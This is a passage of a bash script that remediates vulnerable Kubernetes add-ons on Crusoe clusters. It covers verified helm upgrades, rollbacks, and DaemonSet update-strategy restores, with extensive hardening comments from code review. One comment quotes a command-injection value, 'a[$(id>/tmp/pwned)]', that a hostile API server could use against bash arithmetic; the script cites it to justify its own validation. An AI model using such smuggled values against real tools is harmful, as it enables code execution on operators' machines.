  [[ -z "$why" && $good -lt ${ready:-1} ]] && why="only $good of ${ready:-1} ready pods carry the fix"
  [[ -z "$why" && "$mount" != filtered-ca-certs ]] && why="the /etc/ssl/certs mount is ${mount:-missing}"
  if [[ -z "$why" ]]; then
    result "$OK" "$name" "fixed: ${ready:-?} pods rolled, clean bundle of ${certs:-?} certificates mounted over /etc/ssl/certs"
    applied=$((applied+1))
  else
    result "$BAD" "$name" "rolled out but verification failed: $why; roll back with: $0 --rollback --only $name"
    failures=$((failures+1))
  fi
done

# csi_topology_collision: true when any node carries the stale immutable label
# fs.csi.crusoe.ai/supports-shared-disks=false (written by drivers v0.4.10 and
# older on instance types that did not support shared disks then). Upgrading
# over it crashloops the node-driver-registrar; the label must be fixed by hand
# (recreate the node, or kubectl label --overwrite) — the docs call this the
# Topology label collision on older clusters.
# The bad-node list is computed ONCE and cached (found by review,
# 2026-11-24: the jsonpath form downloads every Node object — status.images
# included, tens of KB per node — and the refusal path called it up to
# three times, ~150 MB on a 1,000-node cluster). The label selector does
# the filtering server-side, so only the matching nodes come back.
CSI_BAD_NODES=""
CSI_PROBE_FAILED=""
csi_topology_collision() {
  if [[ -z "$CSI_BAD_NODES" && -z "$CSI_PROBE_FAILED" ]]; then
    # a FAILED probe must not read as "no bad nodes" (found by review,
    # 2026-11-24: no node-read RBAC or an API blip left the list empty,
    # the function returned false, and the upgrade went ahead — the
    # exact crashloop this guard exists to stop). Record the failure;
    # the caller refuses the upgrade on it.
    if ! CSI_BAD_NODES=$(kc get nodes -l fs.csi.crusoe.ai/supports-shared-disks=false -o name 2>"$tmp/err"); then
      CSI_PROBE_FAILED="cannot check nodes for the stale topology label: $(tr -d '\n' < "$tmp/err")"
    else
      CSI_BAD_NODES=$(printf '%s' "$CSI_BAD_NODES" | sed 's|^node/||' | tr '\n' ' ')
    fi
  fi
  [[ -n "$CSI_BAD_NODES" ]]
}

# ---------- version upgrades (helm) ----------
helm_ok=""   # unchecked until first needed; then "yes" or why helm can't be used
helm_usable() {
  if [[ -z "$helm_ok" ]]; then
    if ! command -v helm >/dev/null 2>&1; then
      helm_ok="helm not found in PATH"
    else
      local v; v=$(helm version --template '{{.Version}}' 2>/dev/null)
      if ver_ge "${v:-0}" "$HELM_MIN"; then helm_ok=yes; else helm_ok="helm ${v:-of unknown version} is older than $HELM_MIN"; fi
    fi
  fi
  [[ $helm_ok == yes ]]
}

# release_daemonsets NS RELEASE: one line per DaemonSet of the helm release, as
# name=updateStrategy=updated/desired. Any add-on is covered: nothing below names
# a specific DaemonSet.
DS_CACHE_KEY=""
DS_CACHE_OUT=""
DS_PROBE_FAILED=""
release_daemonsets() {
  # a FAILED listing must not read as "no OnDelete pods behind" (found
  # by review, 2026-11-24: 2>/dev/null made an API error look like an
  # empty release, so the "already on chart X which has the fix" branch
  # reported OK without ever checking the node-plugin pods). Record the
  # failure; the callers treat a non-empty DS_PROBE_FAILED as a refusal.
  # The listing is cached per (ns, release): behind_daemonsets calls it
  # twice (OnDelete, rolling) and a re-probe would clear the failure
  # recorded by the first call.
  local key="$1/$2"
  if [[ "$key" != "$DS_CACHE_KEY" ]]; then
    DS_CACHE_KEY="$key"
    if ! DS_CACHE_OUT=$(k "$1" get daemonsets -o jsonpath="{range .items[?(@.metadata.annotations.meta\.helm\.sh/release-name==\"$2\")]}{.metadata.name}={.spec.updateStrategy.type}={.status.updatedNumberScheduled}/{.status.desiredNumberScheduled}={.metadata.generation}/{.status.observedGeneration}{\"\n\"}{end}" 2>"$tmp/err"); then
      DS_PROBE_FAILED="cannot list the $2 DaemonSets in $1: $(tr -d '\n' < "$tmp/err")"
      DS_CACHE_OUT=""
      return 1
    fi
    DS_PROBE_FAILED=""
  fi
  [[ -n "$DS_PROBE_FAILED" ]] && return 1
  printf '%s\n' "$DS_CACHE_OUT"
}
# release_deployments NS RELEASE: names of the release's Deployments
# (found by review, 2026-11-25: the "already on chart" OK branch
# checked only DaemonSets, but the CSI driver ships controller
# Deployments and the watch agent a Deployment — an upgrade without
# --wait leaves the new pod in ImagePullBackOff while the old
# ReplicaSet keeps serving, and a re-run printed OK. The same
# rollout_complete rule the image bumps enforce now covers them.)
RELDEP_CACHE_KEY=""
RELDEP_CACHE_OUT=""
RELDEP_PROBE_FAILED=""
release_deployments() {
  local key="$1/$2"
  if [[ "$key" != "$RELDEP_CACHE_KEY" ]]; then
    RELDEP_CACHE_KEY="$key"
    if ! RELDEP_CACHE_OUT=$(k "$1" get deployments -o jsonpath="{range .items[?(@.metadata.annotations.meta\.helm\.sh/release-name==\"$2\")]}{.metadata.name}{\"\n\"}{end}" 2>"$tmp/err"); then
      RELDEP_PROBE_FAILED="cannot list the $2 Deployments in $1: $(tr -d '\n' < "$tmp/err")"
      RELDEP_CACHE_OUT=""
      return 1
    fi
    RELDEP_PROBE_FAILED=""
  fi
  [[ -n "$RELDEP_PROBE_FAILED" ]] && return 1
  printf '%s\n' "$RELDEP_CACHE_OUT"
}
# behind_deployments NS RELEASE: " name" for each release Deployment
# whose rollout has not finished (rollout_complete is the same check
# the image bumps use).
behind_deployments() {
  # >/dev/null (found by review, 2026-11-25: the caller captures this
  # function's stdout, and the un-redirected listing printed every
  # Deployment name into it — so dep_behind was non-empty even when
  # every rollout was complete, and the "already on chart" branch
  # could never report OK)
  release_deployments "$1" "$2" >/dev/null || return 1
  local dep out=""
  while IFS= read -r dep; do
    [[ -z "$dep" ]] && continue
    if ! rollout_complete "$1" "$dep"; then
      out="$out $dep (${RC_AVAIL} available, ${RC_UPDATED} updated, ${RC_TOTAL} pods)"
    fi
  done <<<"$RELDEP_CACHE_OUT"
  printf '%s' "$out"
}
# ondelete_daemonsets NS RELEASE: names of the release's OnDelete DaemonSets.
# CMK sets updateStrategy OnDelete on restart-risky DaemonSets (CRUSOE-76856) so
# that a chart change never restarts their pods under running workloads; their
# pods move to a new version only when someone deletes them.
# ds_probe NS RELEASE: run the listing IN THE PARENT SHELL (found by
# review, 2026-11-24: every caller reached release_daemonsets through
# $(...), so the DS_PROBE_FAILED / DS_CACHE_* assignments died in the
# subshell and every failure guard was dead — a failed listing read as
# "nothing behind" and the upgrade went ahead). The awk filters below
# read DS_CACHE_OUT; call ds_probe first, in the parent.
ds_probe() { release_daemonsets "$1" "$2" >/dev/null; }
# ds_wait_synced NS RELEASE: block until every release DaemonSet's
# controller has observed the current generation (or 60s pass — the
# wait bounds the race, it does not have to win it; a still-unsynced
# DaemonSet is then reported as behind, which is the conservative
# side).
ds_wait_synced() {
  for _ in $(seq 1 12); do
    # CLEAR THE CACHE each iteration (found by review, 2026-11-24:
    # ds_probe returns the cached listing when the key is unchanged, so
    # the poll slept 12x5s on the FIRST snapshot and the verify then
    # judged the stale data — the exact false FAIL this wait exists to
    # prevent)
    DS_CACHE_KEY=""
    ds_probe "$1" "$2" || return 0
    [[ -n "$DS_PROBE_FAILED" ]] && return 0
    # $4 is "gen/obs" (the = split keeps it whole); split it on the /
    if ! printf '%s\n' "$DS_CACHE_OUT" | awk -F= '
      { split($4, g, "/"); if (g[1]+0 > g[2]+0) found=1 }
      END { exit !found }'; then
      return 0
    fi
    sleep 5
  done
}
ondelete_daemonsets() {
  ds_probe "$1" "$2" || return 1
  printf '%s\n' "$DS_CACHE_OUT" | awk -F= '$2=="OnDelete" {print $1}'
}
# behind_daemonsets NS RELEASE STRATEGY: " name (N of M pods)" for each DaemonSet
# with that update strategy that still has pods on an older version. OnDelete and
# rolling DaemonSets are reported apart: only the first needs a manual step; the
# second means the rollout itself did not finish (for example pods that cannot
# be scheduled).
behind_daemonsets() {
  ds_probe "$1" "$2" || return 1
  # $4 is "generation/observedGeneration" (found by review,
  # 2026-11-24: helm --wait returns at once for non-RollingUpdate
  # DaemonSets — exactly the OnDelete ones this catches — so right
  # after an upgrade the status can still show the OLD generation with
  # updated == desired, and the verify reported "all pods ready" while
  # every node-plugin pod still ran the old image. A controller that
  # has not observed the current generation is BEHIND, whatever the
  # counts say.)
  printf '%s\n' "$DS_CACHE_OUT" | awk -F= -v want="$3" '
    { split($3, c, "/"); up=c[1]+0; d=c[2]+0
      split($4, g, "/"); gen=g[1]+0; obs=g[2]+0
      is_od = ($2 == "OnDelete")
      if ((want == "OnDelete") != is_od) next
      if (up < d || obs < gen) printf " %s (%d of %d pods)", $1, d-up, d }'
}
# manual: record a step the user has to take by hand; all of them are repeated
# in one block before the summary so they are not lost in the per-add-on lines
MANUAL=()
manual() { MANUAL+=("$1"); }
# trusted_backup PATH: is this a values file THIS script could have
# written? (found by review, 2026-11-25: the name is a cksum of the
# non-secret API URL, so anyone who can write to the CWD can plant a
# file at it. The file is only trusted when it is a regular non-symlink
# file owned by the current user, mode 0600, in a directory that is not
# group- or world-writable.)
trusted_backup() {
  local f="$1" b_owner b_mode b_dir d_mode
  [[ ! -L "$f" && -f "$f" ]] || return 1
  b_owner=$(stat -c %u "$f" 2>/dev/null || stat -f %u "$f" 2>/dev/null)
  b_mode=$(stat -c %a "$f" 2>/dev/null || stat -f %Lp "$f" 2>/dev/null)
  b_dir=$(dirname -- "$f")
  d_mode=$(stat -c %a "$b_dir" 2>/dev/null || stat -f %Lp "$b_dir" 2>/dev/null)
  [[ "$b_owner" == "$(id -u)" ]] || return 1
  [[ "$b_mode" == "600" ]] || return 1
  [[ -z "$d_mode" ]] && return 1
  [[ $((8#$d_mode & 0022)) -eq 0 ]]
}
# cwd_trusted: does the CURRENT DIRECTORY pass the same check
# trusted_backup applies to a backup's directory? (found by review,
# 2026-11-25: the reinstall path wrote its backup and ran the
# irreversible helm uninstall from a group-writable directory that the
# recovery path's trusted_backup gate then refused — so the automated
# recovery could never finish for a backup the script itself wrote;
# and keep_dir's 0700 directory can be RENAMED by anyone with write
# access to the parent, so the printed "verified" hint could point at
# an attacker's replacement. Both sites now refuse up front instead.)
cwd_trusted() {
  local d_mode d_owner
  d_mode=$(stat -c %a . 2>/dev/null || stat -f %Lp . 2>/dev/null)
  d_owner=$(stat -c %u . 2>/dev/null || stat -f %u . 2>/dev/null)
  [[ -n "$d_mode" ]] || return 1
  [[ "$d_owner" == "$(id -u)" ]] || return 1
  [[ $((8#$d_mode & 0022)) -eq 0 ]]
}
# keep_dir: the private directory every file that outlives the run
# is written into (found by review, 2026-11-25: a random FILE name in a
# shared writable directory stops pre-creation but not the swap — a
# co-tenant with write access to the directory can list the entries,
# unlink or rename the operator's 0600 file, and drop in their own
# between the print and the paste; 0600 protects the contents, not the
# directory entry. A 0700 directory from mktemp -d protects the ENTRY:
# nobody else can create, rename or unlink inside it, so the printed
# hint really names the bytes this run verified. It survives the EXIT
# trap that deletes $tmp.)
KEEP_DIR=""
keep_dir() {
  if [[ -z "$KEEP_DIR" ]]; then
    cwd_trusted || { KEEP_DIR=""; return 1; }
    KEEP_DIR=$(mktemp -d "./crusoe-emudhra-recovery.XXXXXX") || { KEEP_DIR=""; return 1; }
  fi
  printf '%s\n' "$KEEP_DIR"
}
# save_verified_chart SRC NAME FIXED: copy the verified tgz into the
# private keep directory and print its path on stdout. The caller
# captures the path this prints and uses THAT in the hint — no
# predictable name is ever claimed to be verified.
save_verified_chart() {
  local src="$1" name="$2" fixed="$3" keep tmp
  keep=$(keep_dir) || return 1
  tmp="$keep/${name}-chart-${fixed}.tgz"
  if ! ( umask 077; cp "$src" "$tmp" ) 2>/dev/null; then rm -f "$tmp"; return 1; fi
  printf '%s\n' "$tmp"
}
# ondelete_step NS: the manual step for pods of OnDelete DaemonSets
ondelete_step() { printf 'delete their old pods one node at a time when convenient (%s -n %s get pods -o wide), waiting for each replacement to be Running before the next' "$(kubectl_cmd)" "$1"; }
# rollout_complete NS DEPLOY: is the Deployment FULLY rolled out?
# (found by review, 2026-11-25: the image bumps' "already on image"
# branches read only the SPEC, so a re-run turned a previous run's
# failed rollout — set image succeeded, the new pod hit
# ImagePullBackOff or stayed unschedulable — into OK while the old,
# vulnerable pod kept serving. The helm path already enforces this
# rule for its "already on chart" branch; the image paths now share
# it: the spec alone is never enough, the rollout must have
# finished too.)
# the counts are exposed in RC_UPDATED/RC_TOTAL/RC_AVAIL for the
# caller's FAIL message (found by review, 2026-11-25: the message
# printed \${ready:-0}/\${updated:-0} from variables that were local
# to set_image and rollout_complete — always "0 ready, 0 updated",
# whatever the real status, pointing the operator the wrong way)
RC_UPDATED=0; RC_TOTAL=0; RC_AVAIL=0
rollout_complete() {
  local ns="$1" deploy="$2" line gen obs replicas updated total avail
  # one jsonpath call, newline-delimited so `read` cannot collapse
  # empty fields (found by review, 2026-11-25: the first version read
  # updatedReplicas/readyReplicas/observedGeneration separately and
  # tested only "updated == replicas && observedGeneration non-empty
  # && ready >= 1" — which a STUCK rollout satisfies: the new pod in
  # ImagePullBackOff counts as updated, the old pod counts as ready,
  # so the branch printed OK while the old image kept serving; and a
  # Deployment scaled to 0 has updatedReplicas omitted ("" != "0") so
  # the same branch printed FAIL for a correct fix. The full
  # kubectl-rollout-status conditions are checked now: the controller
  # has observed the current generation, every replica is updated, no
  # old pods remain, and every updated replica is available.)
  line=$(k "$ns" get deployment "$deploy" -o jsonpath='{.metadata.generation}{"\n"}{.status.observedGeneration}{"\n"}{.spec.replicas}{"\n"}{.status.updatedReplicas}{"\n"}{.status.replicas}{"\n"}{.status.availableReplicas}' 2>/dev/null) || return 1
  { read -r gen; read -r obs; read -r replicas; read -r updated; read -r total; read -r avail; } <<<"$line"
  [[ -n "$replicas" ]] || return 1
  # every field must be a plain number before it reaches an
  # arithmetic operator (found by review, 2026-11-25: bash evaluates
  # -ge/-eq operands as arithmetic, so a hostile API server returning
  # observedGeneration "a[$(id>/tmp/pwned)]" ran the command on the
  # operator's workstation — the same injection the minor check
  # closes. A non-numeric field reads as "not complete", and the
  # caller's FAIL line carries the honest 0s.)
  for v in "$gen" "$obs" "$replicas" "$updated" "$total" "$avail"; do
    [[ -z "$v" || "$v" =~ ^[0-9]+$ ]] || { RC_UPDATED=0; RC_TOTAL=0; RC_AVAIL=0; return 1; }
  done
  updated=${updated:-0}; total=${total:-0}; avail=${avail:-0}
  RC_UPDATED=$updated; RC_TOTAL=$total; RC_AVAIL=$avail
  [[ "$updated" == "$replicas" ]] || return 1
  [[ -n "$obs" && "$obs" -ge "${gen:-0}" ]] || return 1
  [[ "$total" == "$updated" ]] || return 1
  [[ "$avail" -ge "$updated" ]]
}

for entry in "${UPGRADES[@]}"; do
  IFS='|' read -r name ns release repo fixed floor method app_name fixed_app chart_sha <<<"$entry"
  [[ "$app_name" == - ]] && app_name=""; [[ "$fixed_app" == - ]] && fixed_app=""
  if [[ ${#ONLY[@]} -gt 0 ]]; then
    keep=no; for o in ${ONLY[@]+"${ONLY[@]}"}; do [[ "$o" == "$name" ]] && keep=yes; done
    [[ $keep == yes ]] || continue
  fi

  if [[ "$MODE" == rollback ]]; then
    # the watch-agent fix IS the chart upgrade (0.3.41 -> 0.3.43), applied
    # by UNINSTALL + INSTALL — the old release's history is gone, so
    # `helm rollback` has no earlier revision to return to. The script
    # performs the downgrade itself instead: uninstall the fixed release,
    # pull the pinned old chart, verify its sha256, install it with the
    # saved values backup. (found by review, 2026-11-25: the old message
    # told the operator to do this by hand; the pieces — the values
    # backup, the pull+verify gate, the old-chart pin — already existed.)
    if [[ $method == reinstall ]]; then
      backup="$(backup_path "$name")"
      if ! trusted_backup "$backup"; then
        result "$NA" "$name" "version upgrades are not rolled back by this script; the fix was applied by uninstall + install, and no values backup from that run is present, so there is nothing to roll back to. To go back to the older chart, uninstall and reinstall it yourself; to get the fixed chart back, re-run this script"
        na=$((na+1)); continue
      fi
      # GATE ON THE LIVE RELEASE (found by review, 2026-11-26: the
      # branch went straight from trusted_backup to helm uninstall —
      # so a second --rollback uninstalled the ALREADY-downgraded
      # 0.3.41 and reinstalled 0.3.41 (an outage for nothing), and a
      # backup left over from an interrupted reinstall (no release at
      # all) failed the uninstall and printed "the fixed release may
      # still be in place", which was wrong. The downgrade only runs
      # when the release is really deployed at the fixed chart;
      # anything else is N/A with the honest reason.)
      if ! rb_info=$(hm list -n "$ns" --deployed --failed --pending --uninstalling --filter "^${release}\$" -o json 2>"$tmp/err"); then
        result "$BAD" "$name" "cannot list helm releases in $ns, nothing changed: $(tr -d '\n' < "$tmp/err"). Re-run this script to retry"
        failures=$((failures+1)); continue
      fi
      rb_chart=$(json_field chart <<<"$rb_info"); rb_status=$(json_field status <<<"$rb_info")
      if [[ -z "$rb_chart" ]]; then
        result "$NA" "$name" "nothing to roll back: the cluster has no $ns/$release release (a values backup from an earlier run is still present at $backup — it may contain credentials; delete it once you no longer need it)"
        na=$((na+1)); continue
      fi
      if [[ "$rb_chart" != "$name-$fixed" ]]; then
        result "$NA" "$name" "nothing to roll back: the release is at ${rb_chart}, not the fixed $name-$fixed (it may already have been rolled back). To get the fixed chart, re-run this script"
        na=$((na+1)); continue
      fi
      if [[ "$rb_status" != deployed ]]; then
        # the hand-run state resolution (helm rollback) is a template
        # change that reverts the live OnDelete drift (found by review,
        # 2026-12-01: the hint said "resolve its state" with no OnDelete
        # warning)
        ds_probe "$ns" "$release" || true
        rbstuck_od_names=$(ondelete_daemonsets "$ns" "$release" | tr '\n' ' '); rbstuck_od_names="${rbstuck_od_names% }"
        if [[ -n "$rbstuck_od_names" ]]; then
          result "$NA" "$name" "nothing to roll back: the release is ${rb_status}, not deployed. Resolve its state first (check: $(helm_cmd) -n $ns history $release), then re-run — NB: a helm rollback reverts updateStrategy OnDelete on:$rbstuck_od_names; set it back afterwards (see the manual block)"
          manual "$name: after resolving the release state by hand, set updateStrategy OnDelete back on: $rbstuck_od_names — $(kubectl_cmd) -n $ns patch daemonset <ds> --type merge -p '{\"spec\":{\"updateStrategy\":{\"type\":\"OnDelete\",\"rollingUpdate\":null}}}'"
        else
          result "$NA" "$name" "nothing to roll back: the release is ${rb_status}, not deployed. Resolve its state first (check: $(helm_cmd) -n $ns history $release), then re-run"
        fi
        na=$((na+1)); continue
      fi
      # PULL AND VERIFY THE OLD CHART BEFORE THE UNINSTALL (found by
      # review, 2026-11-26: the uninstall ran first, so an unreachable
      # repo or a failed integrity check left the cluster with NO watch
      # agent — the forward path already pulls and verifies before it
      # changes anything; the downgrade now has the same shape.)
      old_tgz="$tmp/$name-$CWA_OLD_CHART.tgz"
      if ! hm pull "$name" --repo "$repo" --version "$CWA_OLD_CHART" --destination "$tmp" >/dev/null 2>"$tmp/err"; then
        result "$BAD" "$name" "cannot fetch chart $CWA_OLD_CHART for the rollback, nothing changed: $(tr -d '\n' < "$tmp/err"). Re-run this script to retry; a persistent failure means the chart repo is unreachable from this network"
        failures=$((failures+1)); continue
      fi
      actual_sha=$(sha256sum "$old_tgz" 2>/dev/null | awk '{print $1}')
      [[ -z "$actual_sha" ]] && actual_sha=$(shasum -a 256 "$old_tgz" 2>/dev/null | awk '{print $1}')
      if [[ "$actual_sha" != "$CWA_OLD_SHA" ]]; then
        result "$BAD" "$name" "chart $CWA_OLD_CHART failed its integrity check (sha256 ${actual_sha:-none}, expected $CWA_OLD_SHA), nothing was changed or installed. Do not install it: re-run to retry the download, and treat a repeated mismatch as a compromised or changed upstream"
        failures=$((failures+1)); continue
      fi
      # snapshot the confirmed bytes BEFORE anything changes: the
      # install re-reads the backup BY PATH, and the uninstall between
      # them takes seconds (the same TOCTOU the recovery branch defends
      # against)
      backup_snap="$tmp/$name-rollback-values.yaml"
      cp "$backup" "$backup_snap" 2>/dev/null || {
        result "$BAD" "$name" "cannot read the values backup at $backup, nothing changed. Inspect it, fix its permissions, and re-run"
        failures=$((failures+1)); continue
      }
      # capture the OnDelete DaemonSet names BEFORE the uninstall (found
      # by review, 2026-12-01: the uninstall deletes the release's
      # DaemonSets, so the probe must run while they still exist — the
      # apply path captures od_names the same way before its reinstall.
      # The reinstall of the old chart recreates them with the
      # chart-default RollingUpdate, and without this restore a later
      # chart change would roll the log-collector pods under running
      # workloads — the exact restart CRUSOE-76856 exists to prevent.)
      ds_probe "$ns" "$release" || true
      rb_od_names=$(ondelete_daemonsets "$ns" "$release" | tr '\n' ' '); rb_od_names="${rb_od_names% }"
      if [[ -n "$DS_PROBE_FAILED" ]]; then
        result "$BAD" "$name" "cannot roll back: $DS_PROBE_FAILED, so the updateStrategy OnDelete restore the reinstall needs cannot be determined. Nothing changed. Re-run this script to retry; if it persists, check the error above and your cluster access"
        failures=$((failures+1)); continue
      fi
      if ! hm uninstall "$release" -n "$ns" --wait --timeout "$TIMEOUT" >/dev/null 2>"$tmp/err"; then
        result "$BAD" "$name" "rollback uninstall failed, the fixed release may still be in place: $(tr -d '\n' < "$tmp/err"). Re-run this script to retry"
        failures=$((failures+1)); continue
      fi
      if ! hm install "$release" "$old_tgz" -n "$ns" -f "$backup_snap" --wait --timeout "$TIMEOUT" >/dev/null 2>"$tmp/err"; then
        # the failed install already created the DaemonSets with the
        # chart-default strategy, so the OnDelete restore must run HERE
        # too (the same rule as the apply path's failed-install branch)
        for ds in $rb_od_names; do
          if ! k "$ns" patch daemonset "$ds" --type merge -p '{"spec":{"updateStrategy":{"type":"OnDelete","rollingUpdate":null}}}' >/dev/null 2>&1; then
            manual "$name: the failed rollback install may have left DaemonSet $ns/$ds on the chart-default updateStrategy; set OnDelete back before any later chart change: $(kubectl_cmd) -n $ns patch daemonset $ds --type merge -p '{\"spec\":{\"updateStrategy\":{\"type\":\"OnDelete\",\"rollingUpdate\":null}}}'"
          else
            note "$name: restored updateStrategy OnDelete on DaemonSet $ds after the failed rollback install"
          fi
        done
        result "$BAD" "$name" "rollback install of chart $CWA_OLD_CHART failed: $(tr -d '\n' < "$tmp/err"). Its values are in $backup; retry with: $(helm_cmd) install $release $old_tgz -n $ns -f $backup — or re-run this script to reinstall the fixed chart. NB: a hand-run install leaves the release's DaemonSets on the chart-default updateStrategy; set OnDelete back afterwards on:$rb_od_names (see the manual block)"
        if [[ -n "$rb_od_names" ]]; then
          manual "$name: after the hand-run rollback install, set updateStrategy OnDelete back on: $rb_od_names — $(kubectl_cmd) -n $ns patch daemonset <ds> --type merge -p '{\"spec\":{\"updateStrategy\":{\"type\":\"OnDelete\",\"rollingUpdate\":null}}}'"
        fi
        failures=$((failures+1)); continue
      fi
      # restore CMK's out-of-chart updateStrategy OnDelete patches the
      # reinstall dropped (the same loop the apply path runs after its
      # reinstall; the pods are already on the old version, so this
      # restarts nothing)
      rb_od_failed=""
      for ds in $rb_od_names; do
        if k "$ns" patch daemonset "$ds" --type merge -p '{"spec":{"updateStrategy":{"type":"OnDelete","rollingUpdate":null}}}' >/dev/null 2>"$tmp/err"; then
          note "kept updateStrategy OnDelete on DaemonSet $ds"
        else
          rb_od_failed="$rb_od_failed $ds ($(tr -d '\n' < "$tmp/err"))"
          manual "$name: the rollback's reinstall dropped updateStrategy OnDelete from DaemonSet $ns/$ds; set it back: $(kubectl_cmd) -n $ns patch daemonset $ds --type merge -p '{\"spec\":{\"updateStrategy\":{\"type\":\"OnDelete\",\"rollingUpdate\":null}}}'"
        fi
      done
      if [[ -n "$rb_od_failed" ]]; then
        result "$BAD" "$name" "rolled back to chart $CWA_OLD_CHART (verified sha256), values restored, but updateStrategy OnDelete could not be set back on:$rb_od_failed. Manual action needed: see the list below"
        failures=$((failures+1)); continue
      fi
      result "$OK" "$name" "rolled back to chart $CWA_OLD_CHART (verified sha256), values restored. NB: the advisory mandates $fixed; re-run this script to get the fixed chart back"
      applied=$((applied+1)); continue
    else
      # the hand-run helm rollback is another template change: it reverts
      # the live OnDelete drift CMK patches outside the chart, so the
      # suggested command must carry the restore step too (found by
      # review, 2026-12-01: the hint named the rollback without any
      # OnDelete warning, and the operator's rollback silently left the
      # node-plugin DaemonSets on RollingUpdate)
      ds_probe "$ns" "$release" || true
      na_od_names=$(ondelete_daemonsets "$ns" "$release" | tr '\n' ' '); na_od_names="${na_od_names% }"
      if [[ -n "$DS_PROBE_FAILED" ]]; then
        result "$NA" "$name" "version upgrades are not rolled back by this script; to go back, run: $(helm_cmd) -n $ns rollback $release — NB: the rollback reverts updateStrategy OnDelete on the release's DaemonSets, and the OnDelete set could not be listed ($DS_PROBE_FAILED); set it back afterwards: $(kubectl_cmd) -n $ns patch daemonset <ds> --type merge -p '{\"spec\":{\"updateStrategy\":{\"type\":\"OnDelete\",\"rollingUpdate\":null}}}'"
      elif [[ -n "$na_od_names" ]]; then
        result "$NA" "$name" "version upgrades are not rolled back by this script; to go back, run: $(helm_cmd) -n $ns rollback $release — NB: the rollback reverts updateStrategy OnDelete on:$na_od_names; set it back afterwards (see the manual block)"
        manual "$name: after the hand-run helm rollback, set updateStrategy OnDelete back on: $na_od_names — $(kubectl_cmd) -n $ns patch daemonset <ds> --type merge -p '{\"spec\":{\"updateStrategy\":{\"type\":\"OnDelete\",\"rollingUpdate\":null}}}'"
      else
        result "$NA" "$name" "version upgrades are not rolled back by this script; to go back, run: $(helm_cmd) -n $ns rollback $release"
      fi
      na=$((na+1)); continue
    fi
  fi

  if ! helm_usable; then
    # an add-on that is NOT installed is a skip, not a FAIL (found by
    # review, 2026-11-25: the version gate ran before the existence
    # check, so a customer without helm >= 3.14 got two FAIL lines and
    # exit 1 on EVERY cluster — including clusters with neither
    # release, and under --list too. Helm 3 stores releases as
    # Secrets labelled owner=helm,name=<release>, which kubectl can
    # read without helm.)
    # "not installed" only when the probe SUCCEEDS with empty output
    # (found by review, 2026-11-25: an RBAC denial, an API blip or a
    # configmap-driver release all read as "not installed" — a hidden
    # DEBUG-tier skip and exit 0 for a cluster that really runs the
    # vulnerable add-on. A failed probe is a FAIL; a configmap-driver
    # release is probed too.)
    if ! probe=$(kc -n "$ns" get secrets -l "owner=helm,name=$release" -o name 2>"$tmp/err"); then
      # non-empty output required (found by review, 2026-11-25:
      # kubectl exits 0 on an empty listing, so any user who could
      # list ConfigMaps but not Secrets was told "configmap driver"
      # even with no release at all, and the real probe error was
      # never shown)
      if cm_probe=$(kc -n "$ns" get configmaps -l "owner=helm,name=$release" -o name 2>/dev/null) && [[ -n "$cm_probe" ]]; then
        result "$BAD" "$name" "not checked: $helm_ok and its release is stored with the configmap driver. helm $HELM_MIN or later is needed to upgrade it to chart $fixed"
      else
        result "$BAD" "$name" "not checked: $helm_ok and the release probe failed: $(tr -d '\n' < "$tmp/err"). Re-run this script; if it persists, check the error above and your cluster access"
      fi
      failures=$((failures+1)); continue
    fi
    if [[ -z "$probe" ]]; then
      if cm_probe=$(kc -n "$ns" get configmaps -l "owner=helm,name=$release" -o name 2>/dev/null) && [[ -n "$cm_probe" ]]; then
        result "$BAD" "$name" "not checked: $helm_ok and its release is stored with the configmap driver. helm $HELM_MIN or later is needed to upgrade it to chart $fixed"
        failures=$((failures+1)); continue
      fi
      skip_absent "$SKIP" "$name" "not installed (no helm release $ns/$release)"
      continue
    fi
    result "$BAD" "$name" "not checked: $helm_ok. helm $HELM_MIN or later is needed to upgrade it to chart $fixed"
    failures=$((failures+1)); continue
  fi

  # helm 3 lists only deployed and failed releases by default and helm 4 lists
  # every status, so name the statuses we want explicitly
  if ! info=$(hm list -n "$ns" --deployed --failed --pending --uninstalling --filter "^${release}\$" -o json 2>"$tmp/err"); then
    result "$BAD" "$name" "cannot list helm releases in $ns: $(tr -d '\n' < "$tmp/err")"
    failures=$((failures+1)); continue
  fi
  chart=$(json_field chart <<<"$info"); status=$(json_field status <<<"$info"); app=$(json_field app_version <<<"$info")
  current="${chart#"$name"-}"

  # ----- applicability -----
  if [[ -z "$chart" ]]; then
    # older CMKv1 clusters run the legacy telemetry agent and never got the watch agent
    if [[ $name == crusoe-watch-agent ]] && [[ -n "$(hm list -n "$ns" --deployed --failed --pending --uninstalling --filter '^crusoe-telemetry-agent$' -q 2>/dev/null)" ]]; then
      # ADVICE, not a remediation failure: the migration to the watch agent
      # is a platform action; this script can neither perform it nor
      # is its own remediation blocked by something fixable here
      warn_result "$WARN" "$name" "not upgraded: this cluster runs the legacy crusoe-telemetry-agent instead; the migration to the watch agent is a platform action — see the add-on docs (https://docs.crusoe.ai/orchestration/cmk/cmk-addons/#supported-add-ons)"
      manual "$name: this cluster runs the legacy crusoe-telemetry-agent — the migration to the watch agent is a platform action; see the add-on docs (https://docs.crusoe.ai/orchestration/cmk/cmk-addons/#supported-add-ons)"
      continue
    fi
    # A reinstall that failed before helm wrote a release record leaves no
    # release at all, but the backup from that run is still here: report it as a
    # failure, not as "not installed", or a re-run would look clean while the
    # cluster has lost the add-on.
    if [[ $method == reinstall && -f "$(backup_path "$name")" ]]; then
      # the interrupted reinstall's recovery (found by review, 2026-11-24:
      # this branch only printed a hint whose pasted command re-downloaded
      # the chart unverified — bypassing the sha256 pin this script
      # enforces. The script now completes the recovery itself: verify
      # the chart against the pin, then reinstall from the verified tgz
      # with the saved values.
      #
      # MODE-GATED (found by review, 2026-11-24: the install fired under
      # --list and --dry-run too, violating "change nothing" and
      # deleting the backup). list reports the pending recovery; dry-run
      # verifies the chart and reports what would happen; only apply
      # installs.
      #
      # The saved values run through the SAME guards as a live upgrade
      # (found by review, 2026-11-24: the backup path skipped the
      # private-registry, pinned-image and CMKv2 refusals, so a planted
      # values file could point the add-on at any image).
      backup="$(backup_path "$name")"
      # OWNERSHIP gate (found by review, 2026-11-25: the name is a
      # cksum of the non-secret API URL, so anyone who can write to
      # the CWD can plant a file at it; the branch then offered a
      # one-y/N install of attacker-controlled values with
      # cluster-admin helm rights — the content guards below reject
      # image/registry keys, but every other chart value (endpoints,
      # credentials, extra volumes) would still be the attacker's.
      # The file is only trusted when it looks like one this script
      # wrote: a regular non-symlink file owned by the current user,
      # mode 0600, in a directory that is not group- or
      # world-writable. Anything else is refused with the path.)
      if ! trusted_backup "$backup"; then
